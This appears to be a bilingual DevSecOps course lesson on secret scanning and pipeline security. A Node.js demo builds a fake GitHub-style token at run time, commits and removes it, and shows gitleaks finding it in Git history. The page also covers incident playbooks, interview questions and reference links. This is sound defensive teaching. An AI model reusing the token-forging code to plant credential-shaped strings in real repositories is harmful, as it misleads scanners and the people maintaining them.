<p>The most common mistake of a student team (think of your SWP391 group): someone commits a key, notices, deletes the line, commits again. It is like writing the safe code on the company notice board and wiping it — whoever took a photo still has it. <strong>gitleaks</strong> is a secret scanner. Install it from its official GitHub page.</p>
<p><code>04-gitleaks.mjs</code> builds a throwaway repository, invents a fake token <em>while running</em> (so this page contains no token-shaped string), commits it, removes it, and scans twice:</p>
<pre><code class="language-javascript">// Real gitleaks on a temporary repo. The fake secret is assembled AT RUN TIME.
import fs from 'node:fs';
import { randomBytes } from 'node:crypto';
import { execFileSync, spawnSync } from 'node:child_process';
const dir = 'tmp/dso08-leak';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });
const git = (...a) =&gt; execFileSync('git', ['-C', dir, '-c', 'user.name=demo', '-c', 'user.email=demo@example.invalid', '-c', 'commit.gpgsign=false', ...a], { encoding: 'utf8' });

const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const fake = 'gh' + 'p_' + [...randomBytes(36)].map((b) =&gt; abc[b % abc.length]).join('');

git('init', '-q');
fs.writeFileSync(&#96;&#36;{dir}/config.js&#96;, &#96;export const token = "&#36;{fake}";&#92;n&#96;);
git('add', '.'); git('commit', '-qm', 'add config');
fs.writeFileSync(&#96;&#36;{dir}/config.js&#96;, 'export const token = process.env.API_TOKEN;&#92;n');
git('add', '.'); git('commit', '-qm', 'remove token from code');

const scan = (args, label) =&gt; {
  const r = spawnSync('gitleaks', [...args, '--no-banner', '--no-color', '--redact', '--verbose', dir], { encoding: 'utf8' });
  const text = (r.stdout + r.stderr).replace(/&#92;x1b&#92;[[0-9;]*m/g, '');
  console.log(&#96;$ gitleaks &#36;{args.join(' ')} --no-banner --no-color --redact --verbose &#36;{dir}  # &#36;{label}&#96;);
  console.log(text.split('&#92;n').filter((l) =&gt; /^(Finding|Secret|RuleID|File|Line):|INF|WRN/.test(l.trim()) || /(INF|WRN)/.test(l)).join('&#92;n'));
  console.log('exit code:', r.status);
};
scan(['dir'], 'current files');
scan(['git'], 'whole history');</code></pre>
<p>Now run it. Order matters: create the folder, <strong>save the two files into it</strong> (<code>03-doi-tag.mjs</code> from the tj-actions section, <code>04-gitleaks.mjs</code> just above), and only then call <code>node</code>. If you see <code>Cannot find module</code>, the file is not in the folder you are standing in.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Create the folder</span><span class="lz-d"><code>mkdir dso-lab &amp;&amp; cd dso-lab</code></span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Save two files</span><span class="lz-d">Both go inside <code>dso-lab</code>.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Run</span><span class="lz-d"><code>node</code> followed by the file name.</span></div></div>
<pre><code class="language-bash">mkdir dso-lab &amp;&amp; cd dso-lab
node -v        # 22+
git --version
gitleaks version
# STOP here: save 03-doi-tag.mjs and 04-gitleaks.mjs into this dso-lab folder
ls             # 03-doi-tag.mjs  04-gitleaks.mjs
node 03-doi-tag.mjs
node 04-gitleaks.mjs</code></pre>
<p>The output below is from <code>04-gitleaks.mjs</code>:</p>
<div class="out">$ gitleaks dir --no-banner --no-color --redact --verbose tmp/dso08-leak  # current files
1:19PM INF scanned ~44 bytes (44 bytes) in 1.68ms
1:19PM INF no leaks found
exit code: 0
$ gitleaks git --no-banner --no-color --redact --verbose tmp/dso08-leak  # whole history
Finding:     REDACTED
Secret:      REDACTED
RuleID:      github-pat
File:        config.js
Line:        1
1:19PM INF 2 commits scanned.
1:19PM INF scanned ~109 bytes (109 bytes) in 36.8ms
1:19PM WRN leaks found: 1
exit code: 1</div>
<p><code>gitleaks dir</code> looks at the files as they are now: clean. <code>gitleaks git</code> reads the history: found. Exit code 1 is what makes a pipeline step fail. Output copied from one run on the authoring machine (macOS arm64, Node 26.8.1, gitleaks 8.30.1); your times will differ.</p>
<div class="callout warn"><p><strong>Order matters:</strong> revoke or rotate the secret FIRST, clean history second. Deleting commits does not call back the copies, forks and caches. History surgery: <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>; the playbook: <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>.</p></div>
<h3>Cost by stage: why earlier is cheaper</h3>
<p>You may see charts saying a bug costs “100 times more” in production. We could not verify such a multiplier from a source we were able to read, so do not quote one in an interview. What you can show is that the <em>list of work</em> grows. Take one leaked key:</p>
<table><thead><tr><th>Caught when</th><th>Work you must do</th><th>Who is involved</th></tr></thead><tbody><tr><td>Before commit</td><td>Move the value into an environment variable.</td><td>You</td></tr>
<tr><td>After push</td><td>Revoke and reissue the key, update every place using it, check usage logs, then clean history.</td><td>You, whoever runs the servers</td></tr>
<tr><td>After someone used it</td><td>All of the above, plus find what they did, restore data, notify affected people as law and contract require.</td><td>Team, manager, possibly the client</td></tr></tbody></table>
<p>To argue with numbers, make your assumptions visible and let others change them:</p>
<pre><code class="language-text">ASSUMPTIONS (made-up inputs to practise with — replace with your team's):
  caught at pre-commit : 1 person  x   5 min  =    5 person-minutes
  caught after push    : 2 people  x  45 min  =   90 person-minutes
  caught after abuse   : 4 people  x 480 min  = 1920 person-minutes</code></pre>
<h3>How this course relates to what you already know</h3>
<table><thead><tr><th>Course</th><th>It teaches</th><th>This course adds</th></tr></thead><tbody><tr><td><a href="/courses/web-security">Web Security</a></td><td>Flaws inside the application (injection, XSS, access control).</td><td>Tools that find them automatically on every change.</td></tr>
<tr><td><a href="/courses/github-actions">GitHub Actions</a></td><td>CI, secret masking, OIDC, supply-chain basics (chapter 14).</td><td>A whole security pipeline: gates, triage, policy, metrics.</td></tr>
<tr><td><a href="/courses/docker">Docker</a></td><td>Images; scanning and SBOM basics in <a href="/courses/docker/learn?lessonSlug=dk-6-5-quet-chuoi-cung-ung">6.5</a>.</td><td>Blocking gates and rescanning released images.</td></tr>
<tr><td><a href="/courses/git">Git</a> · <a href="/courses/authentication">Authentication</a></td><td>Version control and removing secrets from history; identity and tokens.</td><td>Prevention hooks; pipeline identity.</td></tr>
<tr><td><a href="/courses/infrastructure-as-code">Infrastructure as Code</a> (being written)</td><td>Describing servers as files.</td><td>Scanning those files and applying policy to the plan.</td></tr>
<tr><td><a href="/courses/jenkins-gitlab-ci">Jenkins &amp; GitLab CI</a> (being written)</td><td>Other CI servers.</td><td>The same gates apply there; the syntax differs.</td></tr>
<tr><td><a href="/courses/cloud-container-security">Cloud &amp; Container Security</a> (outline)</td><td>Security of running cloud and Kubernetes.</td><td>Only the part inside the pipeline.</td></tr>
<tr><td><a href="/courses/threat-modeling">Threat Modeling</a> (outline) · <a href="/courses/kubernetes">Kubernetes</a> (being written)</td><td>Designing against threats; admission control in clusters.</td><td>Only the threat model of the pipeline itself.</td></tr></tbody></table>
<h3>What you need before starting</h3>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Must have</span><span class="lz-v"><a href="/courses/git">Git</a> (commit, branch, pull request) and one backend language — Node.js or Java.</span></div>
<div class="lz-layer"><span class="lz-k">Should have</span><span class="lz-v"><a href="/courses/linux-bash">Linux &amp; Bash</a>, basic <a href="/courses/docker">Docker</a>, basic <a href="/courses/github-actions">GitHub Actions</a>.</span></div>
<div class="lz-layer"><span class="lz-k">Helps a lot</span><span class="lz-v"><a href="/courses/web-security">Web Security</a> (start at <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">its first lesson</a>) and <a href="/courses/testing">Testing</a>.</span></div>
<div class="lz-layer"><span class="lz-k">Tools</span><span class="lz-v">Node.js 22 or later, Git, gitleaks, actionlint. The full lab is <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lesson 0.1</a>.</span></div></div>
<h3>What you can do afterwards, and which jobs ask for it</h3>
<ul><li>Add secret, code, dependency, image and IaC checks to a pipeline and decide which ones block.</li><li>Read a finding, judge whether it is reachable and urgent, and close it with evidence.</li><li>Produce an SBOM, sign an artifact, verify before deploy.</li><li>Harden a workflow: minimal permissions, pinned actions, short-lived credentials.</li></ul>
<p>Roles that use this: Intern/Junior DevOps with security awareness (your realistic first target), DevSecOps or AppSec (application security) engineer, and the <em>security champion</em> — a developer who is the team’s security contact. Certificate names worth knowing: CompTIA Security+, GitHub Advanced Security, CKS (Certified Kubernetes Security Specialist). None of them replaces a repository that shows your work. Roles and path in detail: <a href="/courses/devsecops/learn?lessonSlug=dso-0-9-bat-dau-hoc-xong">lesson 0.9</a>.</p>
<h3>Do large organisations really do this?</h3>
<p>Two examples described by the organisations themselves. Microsoft publishes its SDL and states it is a mandatory part of how it develops software. Google documents <strong>Binary Authorization for Borg</strong> (Borg is its internal system that runs services): production software must be reviewed and approved before deployment; the build produces provenance; and Borg only starts a job that satisfies that service’s policy. Notice the shape: code review → verifiable build → record of origin → check at the door. That is chapters 7 and 9 at a very large scale.</p>
<p>For other companies, including outsourcing firms, do not assume what tools they use. In a client project, the client’s security checklist usually decides.</p>
<h3>How it is done at work</h3>
<table><thead><tr><th>Practice</th><th>What it means</th><th>What you, as an intern, do</th></tr></thead><tbody><tr><td>Security champion</td><td>One person in each team is the contact for security questions.</td><td>Ask them before dismissing a finding.</td></tr>
<tr><td>Block few, warn the rest</td><td>Only serious new problems stop a merge or release.</td><td>Read the red check; do not just re-run it.</td></tr>
<tr><td>Exceptions with an expiry</td><td>Accepted risk has a reason, an approver and an end date.</td><td>Never silence a rule without writing why.</td></tr>
<tr><td>Patch deadlines (SLA)</td><td>Time to fix depends on severity.</td><td>Know the date on your ticket.</td></tr>
<tr><td>Least privilege</td><td>Pipeline gets only the <code>permissions</code> it needs; actions pinned by SHA; fresh runner per job.</td><td>Start from <code>contents: read</code>.</td></tr>
<tr><td>No long-lived keys</td><td>OIDC: the job proves its identity and receives a short-lived credential. See <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3</a>.</td><td>Do not paste cloud keys into repository settings without asking.</td></tr>
<tr><td>Evidence</td><td>SBOM, signature and scan results are stored per release, useful for ISO 27001 or SOC 2 audits a client may require.</td><td>Keep the artifacts; do not delete old reports.</td></tr></tbody></table>
<p><strong>What if the scanner blocks a hotfix at 11 pm?</strong> Do not delete the step. Use the written exception path: someone with authority approves, the reason is recorded, the exception expires. If your team has no such path, that is the first thing to propose.</p>
<h3>cuongthai.com today, and when one VPS plus a script is enough</h3>
<p>The setup: one VPS running Docker Compose; images are built on a home machine and pushed to GHCR (GitHub’s container registry); GitHub Actions runs lint and type checks, plus a weekly scheduled job that cleans up disk space on the VPS; deployment is the script <code>deploy-nha.sh</code>; secrets sit in an <code>.env</code> file on the VPS.</p>
<table><thead><tr><th>Supply-chain question</th><th>In the setup described above</th><th>Worth adding first</th></tr></thead><tbody><tr><td>What power does the weekly disk-cleanup job hold on the VPS?</td><td>It runs on GitHub but acts on the server, so it must have some way in. The description does not say which.</td><td>Check its credential and what it may run; cut it down to the cleanup only.</td></tr>
<tr><td>Could a key get committed?</td><td>No secret-scanning step is listed.</td><td>gitleaks as a hook and in CI — cheap, high value.</td></tr>
<tr><td>Which versions are inside the running image?</td><td>No ingredient list is produced by any listed step.</td><td>Save an SBOM with each deploy.</td></tr>
<tr><td>Is the image on the VPS the one that was built?</td><td>The VPS pulls from the registry; no signature check is listed.</td><td>Deploy by image digest; signing later.</td></tr>
<tr><td>Is the build machine part of the threat model?</td><td>It is a home computer that can publish images.</td><td>Write it down: who can use it, what keys it holds.</td></tr></tbody></table>
<div class="note-ct">A real one from this site (10/10/2026): tests run on a personal machine with the real R2 storage key left test junk in the production bucket (98 files cleaned by hand), and an automated run sent a real report email, with dozens of bounces from fake addresses. The fix was a storage and email sandbox outside production. It was not an attack, but the root is the same: a process holding more real power than its job needs.</div>
<p>The site’s smoke test after deploy catches broken routes; it is not a security check. One person, one VPS: you do not need an admission controller or a vulnerability management platform. Start with secret scanning, dependency updates and minimal permissions; add signing and policy when more people or a client can affect what reaches the server.</p>
<h3>The course project: a secure pipeline for LabFlow</h3>
<p>LabFlow is the sample project used across courses: booking lab rooms, borrowing equipment, collecting IoT data, with an AI assistant. You build its security pipeline one milestone per chapter.</p>
<table><thead><tr><th>Milestone</th><th>You hand in</th></tr></thead><tbody><tr><td>0</td><td>A threat model of the pipeline.</td></tr>
<tr><td>1</td><td>A map of gates by stage.</td></tr>
<tr><td>2</td><td>gitleaks pre-commit, history scan, revocation playbook.</td></tr>
<tr><td>3</td><td>SAST with your own rules for LabFlow’s mistakes.</td></tr>
<tr><td>4</td><td>SCA and an update policy.</td></tr>
<tr><td>5</td><td>Image, IaC and Dockerfile scans.</td></tr>
<tr><td>6</td><td>DAST on a temporary environment.</td></tr>
<tr><td>7</td><td>SBOM, signature, provenance.</td></tr>
<tr><td>8</td><td>Hardened workflows: permissions, SHA, OIDC.</td></tr>
<tr><td>9</td><td>Policy as code.</td></tr>
<tr><td>10</td><td>A fix process and metrics.</td></tr>
<tr><td>11</td><td>Everything assembled for LabFlow and a Node.js backend.</td></tr>
<tr><td>12</td><td>Portfolio and interview write-up.</td></tr></tbody></table>
<p>Prefer your own topic? Pick one:</p>
<ul><li>An online-shop API in Express + Prisma.</li><li>Your SWP391 group project (agree with the group first).</li><li>A Spring Boot library or clinic-booking service.</li><li>A mobile app backend from MMA301.</li><li>A personal blog or site you deploy to a VPS.</li><li>Your own choice: ______ (needs a Git repository, at least one dependency and a way to run it).</li></ul>
<div class="callout ok"><p><strong>Register your final course project:</strong> write its name, repository and three things worth protecting in it. Only ever scan or attack systems you own or have written permission to test.</p></div>
<h3>What to study before, alongside and after</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Before</div><div class="lz-nsub"><a href="/courses/git">Git</a> → <a href="/courses/linux-bash">Linux &amp; Bash</a> → <a href="/courses/docker">Docker</a> → <a href="/courses/github-actions">GitHub Actions</a></div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Alongside</div><div class="lz-nsub"><a href="/courses/web-security">Web Security</a>, <a href="/courses/authentication">Authentication</a>, <a href="/courses/infrastructure-as-code">Infrastructure as Code</a></div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">After</div><div class="lz-nsub"><a href="/courses/cloud-container-security">Cloud &amp; Container Security</a>, <a href="/courses/threat-modeling">Threat Modeling</a>, <a href="/courses/incident-response">Incident Response</a> (still being written)</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Roadmaps</div><div class="lz-nsub"><a href="/roadmap/devops">DevOps roadmap</a> · <a href="/roadmap/cyber-security">Cyber security roadmap</a></div></div></div></div>
<h3>What interviewers will ask</h3>
<h4>Intern/Fresher — How do SAST and DAST differ?</h4><ul><li><strong>Sample answer:</strong> SAST reads source code without running it; DAST sends requests to a running application from outside.</li><li><strong>Follow-up “why”:</strong> Why use both? SAST sees code paths and points to a line but may raise false alarms; DAST sees real configuration but only what it can reach.</li><li><strong>Common mistake:</strong> “DAST is just better SAST”, or forgetting SCA covers third-party code.</li></ul>
<h4>Intern/Fresher — You committed an API key. What do you do, in order?</h4><ul><li><strong>Sample answer:</strong> Revoke or rotate it, tell the owner, check usage logs, clean history if still useful, add a gate so it cannot happen again.</li><li><strong>Follow-up “why”:</strong> Why is rewriting history not enough? Clones, forks and caches may already hold it.</li><li><strong>Common mistake:</strong> Starting with “delete the commit”.</li></ul>
<h4>1–2 years — Explain the Codecov or xz-utils incident and how you would reduce the risk.</h4><ul><li><strong>Sample answer:</strong> Codecov: a downloaded script was altered and sent CI environment variables out; pin and verify what you download, give each step only the secrets it needs, rotate after exposure. xz: a backdoor in upstream releases; pin versions, delay adoption, keep SBOMs, rebuild fast.</li><li><strong>Follow-up “why”:</strong> Why is a checksum from the same server weak? Whoever changes the file can change it too.</li><li><strong>Common mistake:</strong> “A scanner would have caught it.” Unknown backdoors are not in any database.</li></ul>
<h4>3+ years — Why pin actions by SHA, and what is the cost? What is an SBOM for?</h4><ul><li><strong>Sample answer:</strong> A tag can be moved, a commit SHA identifies fixed content. The cost is that updates need a tool or a routine. An SBOM lets you find which releases contain a component when a new vulnerability appears.</li><li><strong>Follow-up “why”:</strong> Why can a signed artifact still be malicious? Signing happens after the build; a compromised build gets signed too.</li><li><strong>Common mistake:</strong> Claiming pinning or SBOM makes software secure by itself.</li></ul>
<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol><li>Make a folder <code>dso-lab</code>, save <code>03-doi-tag.mjs</code> and <code>04-gitleaks.mjs</code> from this lesson, run both with <code>node</code>.</li><li>In <code>04-gitleaks.mjs</code>, remove the second commit (the two lines after <code>add config</code>) and run again: explain why both scans now report the token.</li><li>Save <code>pr-unsafe.yml</code> and <code>pr-safe.yml</code>, run <code>actionlint</code> on each.</li><li>At the root of one of YOUR repositories, run <code>gitleaks git --redact --verbose .</code>. For each finding read <code>RuleID</code> (what kind of secret), <code>File</code>, <code>Line</code> and <code>Commit</code>. If it is real, rotate that secret first.</li><li>Milestone 0: draw your project’s path from laptop to server and mark who can change each link and which secrets live there.</li></ol><p><strong>Done when:</strong> you see <code>uses @SHA runs : echo "list changed files"</code>, the history scan ends with <code>leaks found: 1</code>, actionlint complains only about the unsafe file, and your drawing names at least five links.</p></div>
<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">DevSecOps</span><span class="v">Security checks built into the DevOps delivery line, owned by everyone.</span></div>
<div class="kv"><span class="k">Shift-left</span><span class="v">Move a check earlier, without removing later ones.</span></div>
<div class="kv"><span class="k">Supply-chain attack</span><span class="v">Poisoning a link so everyone downstream receives it.</span></div>
<div class="kv"><span class="k">CVE</span><span class="v">Public identifier of one vulnerability.</span></div>
<div class="kv"><span class="k">SBOM</span><span class="v">List of components inside a piece of software.</span></div>
<div class="kv"><span class="k">Provenance</span><span class="v">Record of who built an artifact, from what and how.</span></div>
<div class="kv"><span class="k">Rotate a secret</span><span class="v">Replace it and make the old value useless.</span></div>
<div class="kv"><span class="k">False positive</span><span class="v">A warning about something that is not a real problem.</span></div></div>
<h3>📌 Summary</h3>
<ul><li>DevSecOps means security that is everyone’s job, early and automated, with a loop that ends in a verified fix.</li><li>Milestones you can cite: Microsoft SDL 2004, DevOps around 2009, NIST SSDF February 2022.</li><li>The pipeline holds secrets and release power, which makes it a target: SolarWinds, Codecov, Ultralytics, tj-actions.</li><li>A signature proves no change after signing; it does not prove the build was honest.</li><li>Tags move, SHAs do not; deleted secrets stay in history, so rotate first.</li><li>Start small: secret scanning, minimal permissions, knowing your dependencies.</li></ul>
<h3>📚 Full documentation</h3>
<p>Books (name and author only): <em>Alice and Bob Learn Application Security</em> — Tanya Janca; <em>The DevOps Handbook</em> — Gene Kim, Jez Humble, Patrick Debois, John Willis. Official pages:</p>
<a class="link-card" href="https://owasp.org/www-project-devsecops-guideline/" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">OWASP DevSecOps Guideline</span><span class="lc-sub">How to build and operate a secure delivery pipeline.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10</span><span class="lc-sub">The common classes of web application risk.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-samm/" target="_blank" rel="noopener">
  <span class="lc-ico">📈</span>
  <span class="lc-body"><span class="lc-title">OWASP SAMM</span><span class="lc-sub">Maturity model: measure where a team stands.</span></span>
</a>
<a class="link-card" href="https://csrc.nist.gov/pubs/sp/800/218/final" target="_blank" rel="noopener">
  <span class="lc-ico">🏛️</span>
  <span class="lc-body"><span class="lc-title">NIST SP 800-218 (SSDF 1.1)</span><span class="lc-sub">Secure software development practices, February 2022.</span></span>
</a>
<a class="link-card" href="https://www.microsoft.com/en-us/securityengineering/sdl/about" target="_blank" rel="noopener">
  <span class="lc-ico">🪟</span>
  <span class="lc-body"><span class="lc-title">Microsoft SDL — About</span><span class="lc-sub">The history of the Security Development Lifecycle.</span></span>
</a>
<a class="link-card" href="https://legacy.devopsdays.org/events/2009-ghent/" target="_blank" rel="noopener">
  <span class="lc-ico">🗓️</span>
  <span class="lc-body"><span class="lc-title">devopsdays Ghent 2009</span><span class="lc-sub">The page of the first devopsdays.</span></span>
</a>
<a class="link-card" href="https://slsa.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🏭</span>
  <span class="lc-body"><span class="lc-title">SLSA</span><span class="lc-sub">Supply-chain levels and threats. This lesson read v1.0; check the current version on the site.</span></span>
</a>
<a class="link-card" href="https://docs.cloud.google.com/docs/security/binary-authorization-for-borg" target="_blank" rel="noopener">
  <span class="lc-ico">🏢</span>
  <span class="lc-body"><span class="lc-title">Google — Binary Authorization for Borg</span><span class="lc-sub">How Google checks code and builds before running them.</span></span>
</a>
<a class="link-card" href="https://www.crowdstrike.com/en-us/blog/sunspot-malware-technical-analysis/" target="_blank" rel="noopener">
  <span class="lc-ico">🔬</span>
  <span class="lc-body"><span class="lc-title">CrowdStrike — SUNSPOT analysis</span><span class="lc-sub">Research on how code was inserted during the SolarWinds build.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">📮</span>
  <span class="lc-body"><span class="lc-title">Codecov security update</span><span class="lc-sub">The company’s own account and advice.</span></span>
</a>
<a class="link-card" href="https://logging.apache.org/log4j/2.x/security.html" target="_blank" rel="noopener">
  <span class="lc-ico">🪵</span>
  <span class="lc-body"><span class="lc-title">Apache Log4j security</span><span class="lc-sub">Affected and fixed versions of each CVE.</span></span>
</a>
<a class="link-card" href="https://www.openwall.com/lists/oss-security/2024/03/29/4" target="_blank" rel="noopener">
  <span class="lc-ico">✉️</span>
  <span class="lc-body"><span class="lc-title">oss-security: the xz backdoor</span><span class="lc-sub">The original disclosure message.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 (tj-actions)</span><span class="lc-sub">Affected versions and what to rotate.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">GitHub Actions: secure use</span><span class="lc-sub">Injection, permissions, pinning.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">GitHub code security docs</span><span class="lc-sub">Code scanning, secret scanning, dependency features.</span></span>
</a>
<a class="link-card" href="https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">GitHub Security Lab: preventing pwn requests</span><span class="lc-sub">The dangerous pull_request_target pattern.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Install and usage.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Checker for workflow files.</span></span>
</a>
<a class="link-card" href="https://semgrep.dev/docs/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Semgrep docs</span><span class="lc-sub">SAST rules.</span></span>
</a>
<a class="link-card" href="https://trivy.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Trivy</span><span class="lc-sub">Scanner for images, files and configuration.</span></span>
</a>
<a class="link-card" href="https://www.zaproxy.org/docs/" target="_blank" rel="noopener">
  <span class="lc-ico">🕷️</span>
  <span class="lc-body"><span class="lc-title">ZAP docs</span><span class="lc-sub">DAST — only against your own targets.</span></span>
</a>
<a class="link-card" href="https://docs.sigstore.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🔏</span>
  <span class="lc-body"><span class="lc-title">Sigstore docs</span><span class="lc-sub">Signing and verifying artifacts.</span></span>
</a>
<a class="link-card" href="https://cyclonedx.org/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">CycloneDX</span><span class="lc-sub">One SBOM format.</span></span>
</a>
<a class="link-card" href="https://spdx.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">SPDX</span><span class="lc-sub">The other common SBOM format.</span></span>
</a>
<a class="link-card" href="https://osv.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🗃️</span>
  <span class="lc-body"><span class="lc-title">OSV</span><span class="lc-sub">Open vulnerability database.</span></span>
</a>
<a class="link-card" href="https://www.first.org/cvss/" target="_blank" rel="noopener">
  <span class="lc-ico">🌡️</span>
  <span class="lc-body"><span class="lc-title">FIRST CVSS</span><span class="lc-sub">How severity is scored.</span></span>
</a>
<a class="link-card" href="https://www.first.org/epss/" target="_blank" rel="noopener">
  <span class="lc-ico">🎯</span>
  <span class="lc-body"><span class="lc-title">FIRST EPSS</span><span class="lc-sub">Probability of exploitation in the next 30 days.</span></span>
</a>
<a class="link-card" href="https://openssf.org/" target="_blank" rel="noopener">
  <span class="lc-ico">🤝</span>
  <span class="lc-body"><span class="lc-title">OpenSSF</span><span class="lc-sub">Foundation for open-source security.</span></span>
</a>
<a class="link-card" href="https://scorecard.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">OpenSSF Scorecard</span><span class="lc-sub">Automated checks of a repository’s practices.</span></span>
</a>
<a class="link-card" href="https://www.openpolicyagent.org/docs/latest/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Open Policy Agent</span><span class="lc-sub">Policy as code engine.</span></span>
</a>
<a class="link-card" href="https://www.conftest.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">📏</span>
  <span class="lc-body"><span class="lc-title">Conftest</span><span class="lc-sub">Policy tests for configuration files.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 0 · Bài 0.8 · Bắt đầu tại đây (1/2)</span>
<h2>Đường ống build là một phần của sản phẩm, nên phải được bảo vệ như sản phẩm</h2>
<p class="lead">DevSecOps là gì, từ đâu ra, và vì sao vài vụ tấn công chuỗi cung ứng khiến nó thành cấp bách? Học xong bạn giải thích được với người phỏng vấn, và đã tận mắt thấy bốn ý tưởng tấn công chạy trên máy mình một cách vô hại.</p>
<h3>DevSecOps là gì — nói bằng hình ảnh nhà máy trước</h3>
<p>Hãy hình dung một nhà máy lắp xe máy. Cách cũ: một người kiểm hàng đứng ở cổng xuất kho, mỗi tháng soát xe thành phẩm một lần. Ốc lỏng phát hiện ở đó thì phải tháo cả chiếc xe. Cách mới: lắp camera và cửa kiểm tra dọc dây chuyền, ốc lỏng bị bắt ngay lúc vặn.</p>
<p><strong>DevOps</strong> (phát triển + vận hành) là cách làm việc trong đó người viết phần mềm và người vận hành dùng chung một dây chuyền tự động từ mã tới máy chủ thật. <strong>DevSecOps</strong> (thêm Security — bảo mật) đặt các bước kiểm bảo mật vào chính dây chuyền đó. Ba chữ gói trọn ý: <strong>mọi người</strong> cùng chịu trách nhiệm, làm <strong>sớm</strong>, và làm <strong>tự động</strong>.</p>
<p>Hai chữ bạn sẽ gặp mỗi ngày. <strong>Pipeline</strong> (đường ống) là chuỗi bước tự động chạy sau khi bạn đẩy mã (cài đặt, test, build, phát hành). <strong>CI/CD</strong> (tích hợp liên tục / chuyển giao liên tục) là tên gọi của việc chạy chuỗi đó cho mọi thay đổi.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Commit</span><span class="lz-t">Chặn bí mật</span><span class="lz-d">Một hook (móc tự chạy) trên máy bạn chặn mật khẩu trước khi nó vào Git.</span></div>
<div class="lz-step"><span class="lz-k">Pull request</span><span class="lz-t">Đọc mã</span><span class="lz-d">SAST và kiểm thư viện nhận xét ngay trên thay đổi.</span></div>
<div class="lz-step"><span class="lz-k">Build</span><span class="lz-t">Ghi lại đã cho gì vào</span><span class="lz-d">SBOM: bảng thành phần. Quét ảnh container.</span></div>
<div class="lz-step"><span class="lz-k">Phát hành</span><span class="lz-t">Niêm phong</span><span class="lz-d">Chữ ký và provenance (giấy xuất xứ): ai build, từ cái gì.</span></div>
<div class="lz-step"><span class="lz-k">Chạy thật</span><span class="lz-t">Theo dõi và vá</span><span class="lz-d">Lỗ hổng mới vẫn xuất hiện sau khi giao hàng; phải theo và sửa.</span></div></div>
<p><strong>Shift-left</strong> (dịch sang trái) là dời bước kiểm về phía đầu dây chuyền (dây chuyền vẽ từ trái sang phải). Nó KHÔNG có nghĩa là bỏ các bước kiểm ở bên phải.</p>
<h3>Sáu họ công cụ, nói bằng lời đời thường</h3>
<p>Bạn chưa cần chạy cái nào; mỗi thứ có cả một chương riêng. Hãy nhớ mỗi cái trả lời câu hỏi gì.</p>
<table><thead><tr><th>Tên</th><th>Liên tưởng</th><th>Trả lời câu hỏi</th><th>Chương</th></tr></thead><tbody><tr><td>Quét bí mật (secret scanning)</td><td>Tìm tờ giấy ghi mật khẩu két dán trên bảng tin</td><td>Có khoá/mật khẩu nào trong mã hoặc lịch sử không?</td><td>2</td></tr>
